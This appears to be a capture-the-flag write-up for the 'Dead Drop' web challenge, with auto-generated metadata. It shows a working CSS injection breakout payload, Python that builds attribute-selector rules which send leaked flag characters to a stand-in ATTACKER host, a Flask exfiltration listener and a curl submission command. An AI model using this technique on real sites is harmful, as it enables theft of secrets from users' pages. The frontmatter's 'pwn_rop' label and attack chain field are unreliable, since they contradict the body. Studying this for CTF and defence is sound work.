---
title: "Dead Drop -- BlackHat MEA 2026"
contest: "Unknown CTF"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "text → sudo apt install -y python3 && pip3 install flask requests"
key_payload: "python3 gen_css.py)\" / curl -s -X POST http://HOST/drop --data-urlencode \"message=hi\" --data-urlencode \"css=$(python3 gen_css.py)\""
one_liner: "Dead Drop -- BlackHat MEA 2026"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-Dead Drop -- BlackHat MEA 2026.full.md"
meta_path: "Unknown CTF-Dead Drop -- BlackHat MEA 2026.meta.md"
images_removed: true
images_removed_count: 3
schema_version: "v3.1.0-GitHub-Import"
summary: "Dead Drop -- BlackHat MEA 2026"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 3
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/secopssite/BHMEA26/blob/main/web/dead-drop.md"
wp_author: "secopssite/ShadyHackers"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（BHMEA26）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: BHMEA26"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Dead Drop -- BlackHat MEA 2026

<div align="center">

# Dead Drop -- BlackHat MEA 2026

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Web-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=for-the-badge)

</div>

> Educational, authorized CTF environment (BlackHat MEA Qualification CTF 2026).

## Challenge Information

| Field | Value |
|-------|-------|
| Name | Dead Drop |
| Category | Web (scriptless / CSS injection) |
| Difficulty | Medium |
| Solves | ~242 |
| Prompt | *"...dress up the envelope with a little custom CSS... never meet the courier."* |
| Flag | per-instance — example: `BHFlagY{c94c07c5096315b63847789d4976dc17}` |

## Overview

Your "custom CSS" is placed inside a `<style>` block, but there's a **style-context
breakout**: a payload that *looks* like a CSS comment is parsed by the HTML tokenizer as a
raw-text `</style>` close, letting you inject a **new style block**. With no JS available,
you then leak the private pickup log's flag attribute with a **CSS attribute-selector
prefix oracle**, one character per courier-bot visit.

## Analysis

```text
Breakout   : /*</style><style>ATTACKER_CSS</style><style>*/
Target     : the private pickup-log element's value attribute
Discovery  : CSS attribute selectors ([attr^="..."])
Exfil      : external background-image requests
Recovery   : prefix oracle over the value attribute (char by char)
```

The string `/*</style><style>...</style><style>*/` reads as a CSS comment to a naive
filter, but the HTML parser sees `</style>` and ends the raw-text element — so your middle
`<style>` block is live CSS in the same document as the secret.

## Enumeration

```bash
sudo apt install -y python3 && pip3 install flask requests
# a listener; CSS leaks by firing a background request to you when a selector matches
```

```python
# exfil.py
from flask import Flask, request
app = Flask(__name__)
@app.route("/l")
def l(): print("LEAK:", dict(request.args)); return ("", 204)
app.run(host="0.0.0.0", port=8000)     # reachable by the bot as ATTACKER:8000
```

## Solution

### 1. Break out of the style context + build the prefix oracle

```python
import string
known = "BHFlagY{"                       # extend as you recover chars
rules = "".join(
    f'[data-flag^="{known}{c}"]{{background:url("http://ATTACKER:8000/l?c={c}")}}'
    for c in string.hexdigits.lower()[:16])
css = f'/*</style><style>{rules}</style><style>*/'   # the breakout wrapper
```

### 2. Iterate with the courier bot

```bash
curl -s -X POST http://HOST/drop --data-urlencode "message=hi" --data-urlencode "css=$(python3 gen_css.py)"
# trigger the bot; exfil.py logs the matched char; append to `known`; repeat per position
```

(`solve.py` + `mock.py`, an offline replica used to build the oracle, are in the folder.)

## Flag

Per-instance. Example from a solved run: `BHFlagY{c94c07c5096315b63847789d4976dc17}`
(re-solve for your own instance; the earlier in-event guess `BHFlagY{d0d4a8…}` was a wrong
run/value).

## Notes / gotchas

- The `/*</style><style>…*/` trick beats a filter that only understands CSS comments —
  the HTML tokenizer closes the `<style>` raw-text element regardless.
- No JS ⇒ **CSS exfiltration**: attribute selectors + `background-image` = a per-character
  prefix oracle; a listener logs each leaked char.

## References

- Official author writeup + solver:
  [stack1245/BlackHat-MEA-Qualification-CTF-2026](https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026)
  → `web/Dead Drop/` (`solve.py`, `writeup/en.md`, `analysis/original-write-up.md`).

## Tooling

Flask (exfil listener), curl, Python; CSS raw-text breakout + attribute-selector oracle.
